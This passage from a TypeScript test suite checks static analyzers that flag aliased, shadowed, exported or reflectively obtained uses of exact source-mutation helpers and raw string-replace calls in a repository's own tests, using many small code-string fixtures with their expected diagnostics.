      ownerlessReviewedTransformIds([
        { filename: "docs-consistency.test.ts", id: "reviewed docs special case" },
        { filename: "ghost-invariant.test.ts", id: "ownerless ordinary transform" }
      ])
    ).toEqual(["ownerless ordinary transform", "reviewed docs special case"]);
    const sharedShapeOrdinaryOwnerFixture =
      'function outer() { const direct = source.replace("old", "new"); function inner() { return source.replace("old", "new"); } return direct + inner(); }';
    const sharedShapeOrdinaryOwners = ordinaryTransformOwnerSites(sharedShapeOrdinaryOwnerFixture).map(
      (site) => site.owner
    );
    expect(sharedShapeOrdinaryOwners).toEqual(["function:outer", "function:inner"]);
    expect(sharedShapeOrdinaryOwners.filter((owner) => owner === "function:inner")).toHaveLength(1);
    expect(sharedShapeOrdinaryOwners.filter((owner) => owner === "function:missing")).toHaveLength(0);
    const chainedOrdinarySites = ordinaryTransformOwnerSites(
      'function chain() { return source.replace("old", "new").replaceAll("x", "y"); }'
    );
    expect(chainedOrdinarySites).toHaveLength(2);
    expect(new Set(chainedOrdinarySites.map((site) => site.callStart)).size).toBe(1);
    expect(new Set(chainedOrdinarySites.map((site) => site.accessStart)).size).toBe(2);

    const mutationCallSource = (call: ExactMutationHelperCallIdentity): string =>
      `${call.helper}(${call.sourceIdentifier}, ${JSON.stringify(call.needle)}, ${JSON.stringify(call.replacement)});`;
    const sameCountMissingRollback = [
      mutationCallSource(ABS_PATH_SHARED_WRITE_DELEGATE_MUTATIONS[0]),
      'replaceExactly(realVault, "unrelated authorized-looking target", "synthetic replacement");'
    ].join("\n");
    expect(exactMutationHelperCallCount("abs-path-leak-invariant.test.ts", sameCountMissingRollback)).toBe(2);
    expect(
      exactMutationHelperCallCount(
        "abs-path-leak-invariant.test.ts",
        sameCountMissingRollback,
        ABS_PATH_SHARED_WRITE_DELEGATE_MUTATIONS[0]
      )
    ).toBe(1);
    expect(
      exactMutationHelperCallCount(
        "abs-path-leak-invariant.test.ts",
        sameCountMissingRollback,
        ABS_PATH_SHARED_WRITE_DELEGATE_MUTATIONS[1]
      )
    ).toBe(0);

    const exactHelperImport =
      'import { replaceExactly } from "./helpers/exact-source-mutation.js";\n' +
      'replaceExactly("alpha", "alpha", "omega");';
    expect(exactMutationHelperBindingProblems("abs-path-leak-invariant.test.ts", exactHelperImport)).toEqual([]);
    for (const escapedHelperReference of [
      `${exactHelperImport}\nconst mutate = replaceExactly; void mutate;`,
      'import { replaceExactly } from "./helpers/exact-source-mutation.js";\n' +
        '(replaceExactly)("alpha", "alpha", "omega");',
      'import { replaceExactly } from "./helpers/exact-source-mutation.js";\n' +
        'replaceExactly.call(undefined, "alpha", "alpha", "omega");'
    ]) {
      expect(exactMutationHelperBindingProblems("abs-path-leak-invariant.test.ts", escapedHelperReference)).toEqual(
        expect.arrayContaining([
          expect.stringMatching(/uses exact mutation helper replaceExactly outside a direct censused call/)
        ])
      );
    }
    const erasedHelperReference =
      'import { replaceExactly } from "./helpers/exact-source-mutation.js";\n' +
      "type ExactMutation = typeof replaceExactly;";
    expect(exactMutationHelperBindingProblems("abs-path-leak-invariant.test.ts", erasedHelperReference)).toEqual([]);
    const shadowedHelper =
      `${exactHelperImport}\n{ ` +
      'const replaceExactly = (source: string): string => source; replaceExactly("alpha"); }';
    expect(exactMutationHelperBindingProblems("abs-path-leak-invariant.test.ts", shadowedHelper)).toEqual([
      expect.stringMatching(/shadows exact mutation helper replaceExactly/)
    ]);
    expect(
      exactMutationHelperBindingProblems(
        "abs-path-leak-invariant.test.ts",
        'import { replaceExactly as mutate } from "./helpers/exact-source-mutation.js"; mutate("alpha");'
      )
    ).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/aliases exact mutation helper replaceExactly as mutate/),
        expect.stringMatching(/expected exact helper imports replaceExactly, found/)
      ])
    );

    const unmappedHelperFilename = "cache-isolation-invariant.test.ts";
    const unmappedWeakLocalHelper =
      'function replaceExactly(source: string): string { return source.slice(0); }\nreplaceExactly("alpha");';
    expect(repositoryMutationHelperSurfaceProblems(unmappedHelperFilename, unmappedWeakLocalHelper)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/shadows exact mutation helper replaceExactly/),
        expect.stringMatching(/1 direct exact mutation-helper call\(s\).*absent from their call census/)
      ])
    );
    expect(
      repositoryMutationHelperSurfaceProblems(unmappedHelperFilename, 'replaceExactly("alpha", "alpha", "omega");')
    ).toEqual([expect.stringMatching(/1 direct exact mutation-helper call\(s\).*absent from their call census/)]);
    expect(
      repositoryMutationHelperSurfaceProblems(
        unmappedHelperFilename,
        'const documentation = "replaceExactly()"; void documentation;'
      )
    ).toEqual([]);
    expect(
      repositoryMutationHelperSurfaceProblems(
        unmappedHelperFilename,
        "interface MutationShape { replaceExactly(source: string): string; readonly replaceAllExactly: string }"
      )
    ).toEqual([]);
    const unmappedMemberHelper =
      'const weak = { ["replace" + "Exactly"]: (source: string): string => source.slice(0) };\n' +
      'void weak["replaceExactly"]("alpha");';
    expect(repositoryMutationHelperSurfaceProblems(unmappedHelperFilename, unmappedMemberHelper)).toEqual(
      expect.arrayContaining([expect.stringMatching(/exposes exact mutation helper replaceExactly/)])
    );
    const constKeyMemberHelper =
      'const helperKey = "replaceExactly";\n' +
      "const weak = { [helperKey]: (source: string): string => source.slice(0) };\n" +
      'void weak[helperKey]("alpha");';
    expect(repositoryMutationHelperSurfaceProblems(unmappedHelperFilename, constKeyMemberHelper)).toEqual(
      expect.arrayContaining([expect.stringMatching(/exposes exact mutation helper replaceExactly/)])
    );
    const safeConstKeyMember =
      'const helperKey = "documentMutation";\n' +
      "const ordinary = { [helperKey]: (source: string): string => source };\n" +
      'void ordinary[helperKey]("alpha");';
    expect(repositoryMutationHelperSurfaceProblems(unmappedHelperFilename, safeConstKeyMember)).toEqual([]);
    const unresolvedComposedHelperKey =
      "const weak = { replaceExactly: (source: string): string => source.slice(0) };\n" +
      'void weak[(0, "replaceExactly")]("alpha");';
    expect(repositoryMutationOracleProblems(unmappedHelperFilename, unresolvedComposedHelperKey)).toEqual(
      expect.arrayContaining([expect.stringMatching(/unclassified dynamic computed method access/)])
    );
    const helperExportLabel =
      "const safe = (source: string): string => source.slice(0); export { safe as replaceExactly };";
    expect(repositoryMutationHelperSurfaceProblems(unmappedHelperFilename, helperExportLabel)).toEqual(
      expect.arrayContaining([expect.stringMatching(/exposes exact mutation helper replaceExactly/)])
    );
    const helperReExport = 'export { replaceExactly as hidden } from "./weak.js";';
    expect(repositoryMutationHelperSurfaceProblems(unmappedHelperFilename, helperReExport)).toEqual(
      expect.arrayContaining([expect.stringMatching(/exposes exact mutation helper replaceExactly/)])
    );
    const helperNamespaceExport = 'export * as replaceExactly from "./weak.js";';
    expect(repositoryMutationHelperSurfaceProblems(unmappedHelperFilename, helperNamespaceExport)).toEqual(
      expect.arrayContaining([expect.stringMatching(/exposes exact mutation helper replaceExactly/)])
    );
    const erasedHelperSurfaces = [
      'import type { replaceExactly as ExactMutation } from "./types.js";',
      'import { type replaceAllExactly as AllMutation } from "./helpers/exact-source-mutation.js";',
      "declare const HelperKeys: { readonly replaceExactly: unique symbol };",
      "interface ComputedMutationShape { readonly [HelperKeys.replaceExactly]: string }",
      "declare namespace MutationTypes { interface replaceExactly {} }",
      "class ImplementsMutationShape implements MutationTypes.replaceExactly {}",
      "declare const ordinary: { readonly replaceExactly: unknown };",
      "type MutationLookup = typeof ordinary.replaceExactly;",
      "declare class MutationShape { replaceExactly(source: string): string }",
      "abstract class AbstractShape { abstract replaceExactly(source: string): string }",
      "declare function replaceAllExactly(source: string): string;",
      "void 0;"
    ].join("\n");
    expect(repositoryMutationHelperSurfaceProblems(unmappedHelperFilename, erasedHelperSurfaces)).toEqual([]);
    const concreteHelperInAbstractClass =
      "abstract class WeakMutation { replaceExactly(source: string): string { return source.slice(0); } }";
    expect(repositoryMutationHelperSurfaceProblems(unmappedHelperFilename, concreteHelperInAbstractClass)).toEqual(
      expect.arrayContaining([expect.stringMatching(/exposes exact mutation helper replaceExactly/)])
    );
    const runtimeHelperExtends =
      "declare const MutationBase: { replaceExactly: new () => object }; class WeakMutation extends MutationBase.replaceExactly {}";
    expect(repositoryMutationHelperSurfaceProblems(unmappedHelperFilename, runtimeHelperExtends)).toEqual(
      expect.arrayContaining([expect.stringMatching(/exposes exact mutation helper replaceExactly/)])
    );
    const localAuthorityFilename = "release-integrity.test.ts";
    const unexpectedLocalAuthorityHelper =
      "function replaceIntegerAllExactly(source: string): string { return source.slice(0); }\n" +
      'void replaceIntegerAllExactly("alpha");';
    expect(repositoryMutationHelperSurfaceProblems(localAuthorityFilename, unexpectedLocalAuthorityHelper)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/binds unreviewed local exact mutation helper replaceIntegerAllExactly/),
        expect.stringMatching(/calls unreviewed local exact mutation helper replaceIntegerAllExactly/)
      ])
    );
    expect(
      repositoryMutationHelperSurfaceProblems(
        localAuthorityFilename,
        'const weak = { replaceExactly: (source: string): string => source.slice(0) }; weak["replaceExactly"]("a");'
      )
    ).toEqual(expect.arrayContaining([expect.stringMatching(/exposes exact mutation helper replaceExactly/)]));
    expect(
      repositoryMutationHelperSurfaceProblems(
        localAuthorityFilename,
        'import { replaceExactly as hidden } from "./helpers/exact-source-mutation.js"; void hidden;'
      )
    ).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/must not import the shared helper module/),
        expect.stringMatching(/exposes exact mutation helper replaceExactly/)
      ])
    );
    for (const hiddenSharedImport of [
      'import "./helpers/exact-source-mutation.js";',
      'import {} from "./helpers/exact-source-mutation.js";'
    ]) {
      expect(repositoryMutationHelperSurfaceProblems(localAuthorityFilename, hiddenSharedImport)).toContain(
        "release-integrity.test.ts local exact-mutation authority must not import the shared helper module"
      );
    }
    expect(
      repositoryMutationHelperSurfaceProblems(
        localAuthorityFilename,
        'import type {} from "./helpers/exact-source-mutation.js";'
      )
    ).toEqual([]);

    for (const helper of [...EXACT_MUTATION_HELPERS].sort()) {
      const concealedHelper = [
        "const holder = {};",
        `Object.defineProperty(holder, ${JSON.stringify(helper)}, { value: () => "concealed" });`,
        `Reflect.get(holder, ${JSON.stringify(helper)})("source", "needle", "replacement");`
      ].join("\n");
      expect(
        exactMutationHelperMemberSurfaceProblems(unmappedHelperFilename, concealedHelper),
        `reflective concealment of ${helper}`
      ).toEqual([
        expect.stringMatching(new RegExp(`exposes exact mutation helper ${helper} through a member/property surface`)),
        expect.stringMatching(new RegExp(`exposes exact mutation helper ${helper} through a member/property surface`))
      ]);
      const reflectiveWriterFixtures = [
        [
          "Reflect.defineProperty",
          [
            "const holder = {};",
            `Reflect.defineProperty(holder, ${JSON.stringify(helper)}, { value: () => "concealed" });`,
            'Object.values(holder)[0]("source", "needle", "replacement");'
          ].join("\n")
        ],
        [
          "aliased Reflect.defineProperty",
          [
            "const holder = {};",
            "const define = Reflect.defineProperty;",
            `define(holder, ${JSON.stringify(helper)}, { value: () => "concealed" });`
          ].join("\n")
        ],
        [
          "Reflect.set",
          ["const holder = {};", `Reflect.set(holder, ${JSON.stringify(helper)}, () => "concealed");`].join("\n")
        ],
        [
          "Object.defineProperties",
          [
            "const holder = {};",
            `const key = ${JSON.stringify(helper)};`,
            'const descriptors = { [key]: { value: () => "concealed" } };',
            "Object.defineProperties(holder, descriptors);"
          ].join("\n")
        ],
        [
          "Object.assign plus Object.fromEntries",
          [
            "const holder = {};",
            `const key = ${JSON.stringify(helper)};`,
            'Object.assign(holder, Object.fromEntries([[key, () => "concealed"]]));'
          ].join("\n")
        ],
        [
          "aliased Object.fromEntries with entry carrier",
          [
            `const key = ${JSON.stringify(helper)};`,
            'const entries = [[key, () => "concealed"]];',
            "const fromEntries = Object.fromEntries;",
            "void fromEntries(entries);"
          ].join("\n")
        ]
      ] as const;
      for (const [label, fixture] of reflectiveWriterFixtures) {
        expect(
          exactMutationHelperMemberSurfaceProblems(unmappedHelperFilename, fixture),
          `${label}: ${helper}`
        ).toEqual(
          expect.arrayContaining([
            expect.stringMatching(
              new RegExp(`exposes exact mutation helper ${helper} through a member/property surface`)
            )
          ])
        );
      }
      const reflectiveWrapperFixtures = [
        [
          "Reflect.defineProperty.call",
          `const holder = {}; Reflect.defineProperty.call(Reflect, holder, ${JSON.stringify(helper)}, ` +
            '{ value: () => "concealed" });'
        ],
        [
          "Object.getOwnPropertyDescriptor.call",
          `const holder = {}; Object.getOwnPropertyDescriptor.call(Object, holder, ${JSON.stringify(helper)});`
        ],
        [
          "Reflect.apply Reflect.getOwnPropertyDescriptor",
          `const holder = {}; Reflect.apply(Reflect.getOwnPropertyDescriptor, Reflect, ` +
            `[holder, ${JSON.stringify(helper)}]);`
        ],
        [
          "Reflect.defineProperty.apply",
          `const holder = {}; Reflect.defineProperty.apply(Reflect, [holder, ${JSON.stringify(helper)}, ` +
            '{ value: () => "concealed" }]);'
        ],
        [
          "Reflect.apply Reflect.defineProperty",
          `const holder = {}; Reflect.apply(Reflect.defineProperty, Reflect, [holder, ${JSON.stringify(helper)}, ` +
            '{ value: () => "concealed" }]);'
        ],
        [
          "partially bound Reflect.defineProperty",
          `const holder = {}; const define = Reflect.defineProperty.bind(Reflect, holder, ${JSON.stringify(helper)}); ` +
            'define({ value: () => "concealed" });'
        ],
        [
          "Reflect.set.call",
          `const holder = {}; Reflect.set.call(Reflect, holder, ${JSON.stringify(helper)}, () => "concealed");`
        ],
        [
          "Object.defineProperties.apply",
          `const holder = {}; const key = ${JSON.stringify(helper)}; ` +
            'Object.defineProperties.apply(Object, [holder, { [key]: { value: () => "concealed" } }]);'
        ],
        [
          "Object.assign.call plus Object.fromEntries",
          `const holder = {}; Object.assign.call(Object, holder, ` +
            `Object.fromEntries([[${JSON.stringify(helper)}, () => "concealed"]]));`
        ],
        [
          "Object.fromEntries.call",
          `void Object.fromEntries.call(Object, [[${JSON.stringify(helper)}, () => "concealed"]]);`
        ]
      ] as const;
      for (const [label, fixture] of reflectiveWrapperFixtures) {
        expect(
          exactMutationHelperMemberSurfaceProblems(unmappedHelperFilename, fixture),
          `${label}: ${helper}`
        ).toEqual(
          expect.arrayContaining([
            expect.stringMatching(
              new RegExp(`exposes exact mutation helper ${helper} through a member/property surface`)
            )
          ])
        );
      }
    }
    expect(
      exactMutationHelperMemberSurfaceProblems(
        unmappedHelperFilename,
        [
          "const holder = {};",
          'Object.defineProperty(holder, "safeMutation", { value: () => "safe" });',
          'Reflect.get(holder, "safeMutation")();',
          'Object.getOwnPropertyDescriptor(holder, "safeMutation");',
          'Reflect.getOwnPropertyDescriptor(holder, "safeMutation");'
        ].join("\n")
      )
    ).toEqual([]);
    expect(
      exactMutationHelperMemberSurfaceProblems(
        unmappedHelperFilename,
        [
          "const holder = {};",
          "const Reflect = { defineProperty: () => true, getOwnPropertyDescriptor: () => undefined, set: () => true };",
          "const Object = { assign: () => holder, defineProperties: () => holder, fromEntries: () => holder, getOwnPropertyDescriptor: () => undefined };",
          'Reflect.defineProperty(holder, "replaceExactly", { value: () => "safe" });',
          'Reflect.set(holder, "replaceAllExactly", () => "safe");',
          'Reflect.defineProperty.call(Reflect, holder, "replaceExactly", { value: () => "safe" });',
          'Reflect.apply(Reflect.set, Reflect, [holder, "replaceAllExactly", () => "safe"]);',
          'Object.defineProperties(holder, Object.fromEntries([["replaceIntegerAllExactly", { value: () => "safe" }]]));',
          'Object.assign(holder, Object.fromEntries([["replaceExactly", () => "safe"]]));',
          'Object.fromEntries.call(Object, [["replaceIntegerAllExactly", () => "safe"]]);',
          'Object.getOwnPropertyDescriptor(holder, "replaceExactly");',
          'Reflect.getOwnPropertyDescriptor(holder, "replaceAllExactly");'
        ].join("\n")
      )
    ).toEqual([]);
    expect(
      exactMutationHelperMemberSurfaceProblems(
        unmappedHelperFilename,
        [
          "const holder = {};",
          "const Object = { defineProperty: () => holder };",
          'const Reflect = { get: () => () => "safe" };',
          'Object.defineProperty(holder, "replaceExactly", { value: () => "safe" });',
          'Reflect.get(holder, "replaceAllExactly")();'
        ].join("\n")
      )
    ).toEqual([]);

    const mutationInventoryFile = "abs-path-leak-invariant.test.ts";
    expect(
      repositoryMutationOracleProblems(
        mutationInventoryFile,
        "type Replacer = Parameters<typeof String.prototype.replace>[1];"
      )
    ).toEqual([]);
    expect(repositoryMutationOracleProblems(mutationInventoryFile, '// value.replace("old", "new")')).toEqual([]);
    for (const rawAccess of [
      'const weakened = source.replace("old", "new");',
      'const weakened = source["replaceAll"]("old", "new");',
      'const weakened = source["re" + "place"]("old", "new");',
      'const rawMutation = source[("replace")];',
      "const rawMutation = source.replace;",
      'const { ["replace"]: rawMutation } = source;',
      "const { replaceAll: rawMutation } = source;",
      '({ ["re" + "place"]: rawMutation } = source);',
      "({ replace } = source);",
      "for ({ replaceAll: rawMutation } of sources) {}",
      "for ({ replace: rawMutation } in sources) {}",
      "const rawMutation = String.prototype.replace;",
      'function replaceExactly(source: string): string { return source.replace("old", "new"); }'
    ]) {
      expect(repositoryMutationOracleProblems(mutationInventoryFile, rawAccess)).toEqual([
        expect.stringMatching(/unclassified raw \.(?:replace|replaceAll) (?:access|(?:assignment )?binding)/)
      ]);
    }
    expect(
      repositoryMutationOracleProblems(
        mutationInventoryFile,
        'const method = "replace";\nconst weakened = source[method]("old", "new");'
      )
    ).toEqual([expect.stringMatching(/unclassified raw \.replace access/)]);
    for (const reflectiveRawAccess of [
      'const rawMutation = Reflect.get(source, "replace");',
      'declare const Reflect: { get(target: unknown, key: PropertyKey): unknown }; Reflect.get(source, "replace");',
      'import type Reflect = require("safe"); Reflect.get(source, "replace");',
      'const method = "re" + "place"; const rawMutation = Reflect.get(source, method);',
      'const rawMutation = Object.getOwnPropertyDescriptor(source, "replace")?.value;',
      'declare const Object: { getOwnPropertyDescriptor(target: unknown, key: PropertyKey): PropertyDescriptor | undefined }; Object.getOwnPropertyDescriptor(source, "replaceAll")?.value;',
      'const method = "replaceAll"; const rawMutation = Reflect.getOwnPropertyDescriptor(source, method)?.value;',
      'Reflect.apply(Reflect.get(source, "replace"), source, ["old", "new"]);',
      'const getter = Reflect["get"]; getter(source, "replace");',
      'const key = "get"; const getter = Reflect[key]; getter(source, "replaceAll");',
      'let getter = Reflect.get; getter(source, "replace");',
      'let getter; getter = Reflect.get; getter(source, "replaceAll");',
      'let getter = () => "safe"; getter = Reflect.get; getter(source, "replace");',
      'const getter = Reflect.get.bind(Reflect); getter(source, "replaceAll");',
      'const getter = Reflect.get.bind(); getter(source, "replace");',
      'let alias; let getter; getter = alias = Reflect.get; getter(source, "replace");',
      'let getter; ({ get: getter } = Reflect); getter(source, "replaceAll");',
      'let getter; ({ get: getter = () => "safe" } = Reflect); getter(source, "replace");',
      'let getter; ({ get: getter = Reflect.get } = {}); getter(source, "replaceAll");',
      'let getter; ({ getter = Reflect.get } = {}); getter(source, "replace");',
      'let getter; getter ||= Reflect.get; getter(source, "replace");',
      'let getter; getter ??= Reflect.get; getter(source, "replaceAll");',
      'let getter = Reflect.get; getter &&= Reflect.get; getter(source, "replace");',
      'let getter = Reflect.get; (getter ||= () => "safe")(source, "replace");',
      'const getter = (0, Reflect.get); getter(source, "replace");',
      'const getter = Reflect.get || (() => "safe"); getter(source, "replaceAll");',
      'const R = Reflect; const getter = R.get; getter(source, "replace");',
      'let R = Reflect; const getter = R.get; getter(source, "replaceAll");',
      'let R = Reflect; const getter = (R ||= {}).get; getter(source, "replace");',
      'const getter = (0, Reflect).get; getter(source, "replaceAll");',
      'const { get: getter } = Reflect; getter(source, "replace");',
      'const { get: getter = Reflect.get } = {}; getter(source, "replace");',
      'const { getter = Reflect.get } = {}; getter(source, "replaceAll");',
      'let { get: getter } = Reflect; getter(source, "replaceAll");',
      'let { get: getter } = { get: () => "safe" }; getter = Reflect.get; getter(source, "replace");',
      'const descriptor = Object.getOwnPropertyDescriptor; descriptor(source, "replace")?.value;',
      'const { getOwnPropertyDescriptor: descriptor } = Object; descriptor(source, "replaceAll")?.value;',
      'const getter = globalThis.Reflect.get; getter(source, "replace");',
      'const descriptor = globalThis.Object.getOwnPropertyDescriptor; descriptor(source, "replace")?.value;',
      '{ const globalThis = { Reflect: { get: () => "safe" } }; void globalThis; } globalThis.Reflect.get(source, "replace");',
      'Reflect.get.call(Reflect, source, "replace");',
      'Reflect.get.apply(Reflect, [source, "replace"]);',
      'Reflect["get"]["apply"](Reflect, [source, "replaceAll"]);',
      'Object.getOwnPropertyDescriptor.call(Object, source, "replace")?.value;',
      'Reflect.apply(Reflect.get, Reflect, [source, "replace"]);'
    ]) {
      expect(repositoryMutationOracleProblems(mutationInventoryFile, reflectiveRawAccess), reflectiveRawAccess).toEqual(
        [expect.stringMatching(/reflectively acquires raw \.(?:replace|replaceAll)/)]
      );
    }
    for (const reviewedReflectiveAccess of [
      "const value = Reflect.get(target, property, target);",
      'const value = Reflect.get(source, "includes");',
      'const Reflect = { get: () => "safe" }; Reflect.get(source, "replace");',
      'import Reflect = require("safe"); Reflect.get(source, "replace");',
      'const globalThis = { Reflect: { get: () => "safe" } }; globalThis.Reflect.get(source, "replace");',
      '{ const globalThis = { Reflect: { get: () => "safe" } }; globalThis.Reflect.get(source, "replace"); }',
      'const method = "replace"; { const method = "includes"; Reflect.get(source, method); }',
      'const getter = Reflect.get; { const getter = () => "safe"; getter(source, "replace"); }',
      'let getter = () => "safe"; getter(source, "replace");',
      'const getter = (() => "safe").bind(null); getter(source, "replace");',
      'const getter = Reflect.get.bind(Reflect, source, "includes"); getter();',
      'let getter; ({ get: getter } = { get: () => "safe" }); getter(source, "replace");',
      'let getter; ({ get: getter = () => "safe" } = {}); getter(source, "replace");',
      'let getter; ({ getter = () => "safe" } = {}); getter(source, "replace");',
      'let getter; getter ||= () => "safe"; getter(source, "replace");',
      'let getter; (getter ||= () => "safe")(source, "replace");',
      'let R; const getter = (R ||= { get: () => "safe" }).get; getter(source, "replace");',
      'const getter = (0, () => "safe"); getter(source, "replace");',
      'const getter = undefined || (() => "safe"); getter(source, "replace");',
      'const getter = (0, { get: () => "safe" }).get; getter(source, "replace");',
      "const getter = Reflect.get; const value = getter(source, property); void value;",
      "const descriptor = Object.getOwnPropertyDescriptor(source, property); void descriptor;",
      "const iterator = Array.prototype[Symbol.iterator]; Reflect.apply(iterator, [], []);",
      "declare const Symbol: SymbolConstructor; const iterator = source[Symbol.iterator]; Reflect.apply(iterator, source, []);",
      'Reflect.get.call(Reflect, source, "includes");',
      'Reflect.get.apply(Reflect, [source, "includes"]);',
      'Reflect["get"]["apply"](Reflect, [source, "includes"]);',
      [
        "const proxy = new Proxy(target, {",
        "  get(target, property) {",
        "    const value = Reflect.get(target, property, target);",
        '    return typeof value === "function" ? value.bind(target) : value;',
        "  }",
        "});",
        "void proxy;"
      ].join("\n")
    ]) {
      expect(
        repositoryMutationOracleProblems(mutationInventoryFile, reviewedReflectiveAccess),
        reviewedReflectiveAccess
      ).toEqual([]);
    }
    for (const dynamicReflectiveInvocation of [
      'Reflect.get(source, property)("old", "new");',
      'const rawMutation = Reflect.get(source, property); rawMutation("old", "new");',
      'const getter = Reflect.get; const rawMutation = getter(source, property); rawMutation.call(source, "old", "new");',
      'Reflect.apply(Reflect.get(source, property), source, ["old", "new"]);',
      'const apply = Reflect.apply; apply(Reflect.get(source, property), source, ["old", "new"]);',
      'const descriptor = Object.getOwnPropertyDescriptor(source, property); descriptor.value("old", "new");',
      'const { value } = Reflect.getOwnPropertyDescriptor(source, property); value("old", "new");',
      'const rawMutation = Reflect.get(source, property); const bound = rawMutation.bind(source); bound("old", "new");',
      'Reflect.get.call(Reflect, source, property)("old", "new");',
      'Reflect.get.apply(Reflect, [source, property])("old", "new");',
      'Reflect["get"]["apply"](Reflect, [source, property])("old", "new");',
      'Reflect.apply(Reflect.get, Reflect, [source, property])("old", "new");',
      'const getter = Reflect.get.bind(Reflect); getter(source, property)("old", "new");',
      'let getter; ({ get: getter } = Reflect); getter(source, property)("old", "new");',
      "const Symbol = { iterator: getMethod() }; const rawMutation = source[Symbol.iterator]; Reflect.apply(rawMutation, source, []);"
    ]) {
      expect(repositoryMutationOracleProblems(mutationInventoryFile, dynamicReflectiveInvocation)).toEqual([
        expect.stringMatching(/invokes a value extracted from an unresolved dynamic computed method/)
      ]);
    }
    expect(repositoryMutationOracleProblems(mutationInventoryFile, 'source[getMethod()]("old", "new");')).toEqual([
      expect.stringMatching(/dynamic computed method access; replace\/replaceAll cannot be excluded/)
    ]);
    expect(repositoryMutationOracleProblems(mutationInventoryFile, "source[getMethod()]`old`;")).toEqual([
      expect.stringMatching(/dynamic computed method access; replace\/replaceAll cannot be excluded/)
    ]);
    for (const knownSafeComputedCall of [
      'source["includes"]("needle");',
      'const method = "includes"; source[method]("needle");',
      'source["includes"]`needle`;'
    ]) {
      expect(repositoryMutationOracleProblems(mutationInventoryFile, knownSafeComputedCall)).toEqual([]);
    }
    const staticArrayCarrier = [
      "const slot = 0;",
      "const carrier = [source[getMethod()]];",
      'carrier[slot]("old", "new");'
    ].join("\n");
    expect(repositoryMutationOracleProblems(mutationInventoryFile, staticArrayCarrier)).toEqual([
      expect.stringMatching(/invokes a value extracted from an unresolved dynamic computed method/)
    ]);
    const safeStaticArrayCarrier = [
      "const slot = 0;",
      'const carrier = [source["includes"]];',
      'carrier[slot]("needle");'
    ].join("\n");
    expect(repositoryMutationOracleProblems(mutationInventoryFile, safeStaticArrayCarrier)).toEqual([]);
    for (const arrayCarrierInvocation of [
      'const [rawMutation] = [source[getMethod()]]; rawMutation("old", "new");',
      'let rawMutation; const carrier = [source[getMethod()]]; [rawMutation] = carrier; rawMutation("old", "new");',
      'const invoke = ([rawMutation]) => rawMutation("old", "new"); invoke([source[getMethod()]]);',
      'const carrier = [source[getMethod()]]; carrier.at(0)("old", "new");',
      'const carrier = [...[source[getMethod()]]]; carrier[0]("old", "new");',
      'const [...rest] = [source[getMethod()]]; rest[0]("old", "new");',
      "const carrier = [source[getMethod()]]; const rawMutation = carrier[getIndex()]; " + 'rawMutation("old", "new");',
      'const [[rawMutation]] = [[source[getMethod()]]]; rawMutation("old", "new");',
      'let rawMutation; const carrier = [[source[getMethod()]]]; [[rawMutation]] = carrier; rawMutation("old", "new");',
      'for (const rawMutation of [source[getMethod()]]) rawMutation("old", "new");',
      'for (const [rawMutation] of [[source[getMethod()]]]) rawMutation("old", "new");',
      '[source[getMethod()]].forEach((rawMutation) => rawMutation("old", "new"));',
      'const invoke = (rawMutation) => rawMutation("old", "new"); [source[getMethod()]].forEach(invoke);',
      "const invokeLast = (...args: unknown[]) => { const rawMutation = args[args.length - 1]; " +
        'rawMutation("old", "new"); }; invokeLast(0, source[getMethod()]);'
    ]) {
      expect(
        repositoryMutationOracleProblems(mutationInventoryFile, arrayCarrierInvocation),
        arrayCarrierInvocation
      ).toEqual([expect.stringMatching(/invokes a value extracted from an unresolved dynamic computed method/)]);
    }
    for (const safeArrayCarrierInvocation of [
      'const [method] = [source["includes"]]; method.call(source, "needle");',
      'let method; const carrier = [source["includes"]]; [method] = carrier; method.call(source, "needle");',
      'const invoke = ([method]) => method.call(source, "needle"); invoke([source["includes"]]);',
      'const carrier = [source["includes"]]; carrier.at(0).call(source, "needle");',
      'const carrier = [...[source["includes"]]]; carrier[0].call(source, "needle");',
      'for (const method of [source["includes"]]) method.call(source, "needle");',
      '[source["includes"]].forEach((method) => method.call(source, "needle"));',
      "const invokeLast = (...args: unknown[]) => { const callback = args[args.length - 1]; " +
        'if (typeof callback === "function") callback(); }; invokeLast(0, () => undefined);'
    ]) {
      expect(
        repositoryMutationOracleProblems(mutationInventoryFile, safeArrayCarrierInvocation),
        safeArrayCarrierInvocation
      ).toEqual([]);
    }
    for (const extractedDynamicMethod of [
      'const rawMutation = source[getMethod()]; rawMutation.call(source, "old", "new");',
      'let rawMutation; rawMutation = source[getMethod()]; rawMutation("old", "new");',
      'let alias; let rawMutation; rawMutation = alias = source[getMethod()]; rawMutation("old", "new");',
      'let rawMutation; rawMutation ||= source[getMethod()]; rawMutation("old", "new");',
      'let rawMutation = source[getMethod()]; (rawMutation ||= () => "safe")("old", "new");',
      'const rawMutation = (0, source[getMethod()]); rawMutation.call(source, "old", "new");',
      'const rawMutation = source[getMethod()]; const alias = rawMutation; alias.apply(source, ["old", "new"]);',
      'const invoke = (fn) => fn.call(source, "old", "new"); invoke(source[getMethod()]);',
      'const invoke = ((fn) => fn.call(source, "old", "new")); invoke(source[getMethod()]);',
      'const invoke = (fn) => fn.call(source, "old", "new"); const alias = invoke; alias(source[getMethod()]);',
      'const invoke = (fn) => fn.call(source, "old", "new"); let alias; alias = invoke; alias(source[getMethod()]);',
      'const invoke = (fn) => fn.call(source, "old", "new"); let alias = () => "safe"; alias = invoke; alias(source[getMethod()]);',
      '({ rawMutation: source[getMethod()] }).rawMutation("old", "new");',
      'const key = "rawMutation"; ({ rawMutation: () => "safe", [key]: source[getMethod()] }).rawMutation("old", "new");',
      'const holder = { rawMutation: source[getMethod()] }; holder.rawMutation("old", "new");',
      'const rawMutation = source[getMethod()]; const holder = { rawMutation }; holder.rawMutation("old", "new");',
      'const rawMutation = source[getMethod()]; const holder = { rawMutation }; holder["rawMutation"]("old", "new");',
      'const rawMutation = source[getMethod()]; const holder = { rawMutation }; holder["rawMutation"].call(source, "old", "new");',
      'const rawMutation = source[getMethod()]; ({ rawMutation }).rawMutation("old", "new");',
      'const key = "rawMutation"; const holder = { [key]: source[getMethod()] }; holder.rawMutation("old", "new");',
      'const key = "rawMutation"; const holder = {}; holder[key] = source[getMethod()]; holder.rawMutation("old", "new");',
      'const holder = { rawMutation: source[getMethod()] }; const alias = holder; alias.rawMutation("old", "new");',
      'const holder = {}; const alias = holder; alias.rawMutation = source[getMethod()]; holder.rawMutation("old", "new");',
